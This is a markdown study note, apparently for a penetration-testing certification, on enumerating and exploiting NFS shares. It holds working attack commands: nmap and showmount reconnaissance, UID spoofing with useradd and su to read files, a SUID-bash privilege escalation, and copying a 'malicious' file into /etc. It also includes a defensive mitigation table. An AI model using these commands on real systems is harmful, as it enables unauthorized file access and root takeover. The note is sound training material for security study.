---
tags:
  - cpts
  - penetration-testing
  - "NFS Enumeration"
date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# NFS (Network File System) Enumeration

> **🎯 Objective:** Learn how to enumerate and exploit vulnerabilities in Network File Systems.

---

## 📋 Overview

Network File System (NFS) is a network file system developed by Sun Microsystems, used primarily between Linux and Unix systems. It uses ONC-RPC/SUN-RPC protocol on TCP/UDP port 111 and main service runs on TCP/UDP port 2049.

**Key Concepts:**
- ONC-RPC/SUN-RPC
- XDR (External Data Representation)
- NFS Versions (v2, v3, v4, v4.1)

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Scan essential NFS ports
nmap -p111,2049 -sV -sC <target>

# Comprehensive NFS scan
nmap -p- --script nfs* <target> -sV
```

### Service-Specific Enumeration
```bash
# Get RPC service information
nmap -p111 --script rpcinfo <target>
rpcinfo -p <target>

# Discover NFS shares
showmount -e <target>
nmap --script nfs-ls,nfs-showmount,nfs-statfs <target> -p2049
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `/etc/exports` | NFS configuration file |

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| `rw` permissions on shares | Unauthorized write access | High |
| `insecure` option enabled | Allows non-root ports | Medium |
| `no_root_squash` setting | Preserves root privileges | Critical |

### Misconfiguration Checklist
- [ ] Check for `rw` permissions
- [ ] Ensure `secure` is set
- [ ] Verify no `no_root_squash`
- [ ] Review `/etc/exports`

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Authentication Bypass
```bash
# Check file ownership
ls -n /mnt/nfs-share/

# Create local user with matching UID
useradd -u 1000 nfsuser

# Switch to created user
su nfsuser

# Access files with proper permissions
cat /mnt/nfs-share/sensitive-file.txt
```

### Attack Vector 2: Privilege Escalation (SUID Binary Upload)
```bash
# Create SUID binary
cp /bin/bash /mnt/nfs-share/rootbash
chmod +s /mnt/nfs-share/rootbash

# Execute from target system
./rootbash -p
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Check for SUID/SGID binaries
find /mnt/nfs-share -perm -4000 -o -perm -2000
```

### Persistence & Lateral Movement
```bash
# Upload malicious files to critical directories
cp /mnt/nfs-share/malicious-file.txt /etc/
```

---

## 🗺️ Exam Mental Model

```text
NFS Enumeration -> Port Scanning (111, 2049) -> RPC Info Gathering -> NFS Share Discovery -> Mount Shares -> Check Permissions & Ownership -> Exploit Vulnerabilities
```

> [!SUCCESS] NFS Rule of Thumb
> Always check for `no_root_squash` and ensure proper permissions are set.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Authentication Bypass | Monitor file access logs | Enable root squashing, restrict write access |
| Privilege Escalation | Check for SUID/SGID binaries | Disable unnecessary permissions, monitor changes |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. NFS relies on UID/GID mapping without proper authentication.
> 2. `no_root_squash` allows root access to shares.
> 3. Regularly audit `/etc/exports`.

---

## 🔗 Related Topics

- [[NFS Security]]
- [[Linux Privilege Escalation]]
- [[Network Scanning Techniques]]

---

## 🧪 Practice

- [ ] HTB Room: NFS Enumeration
- [ ] CTF Challenge: Exploit NFS Vulnerabilities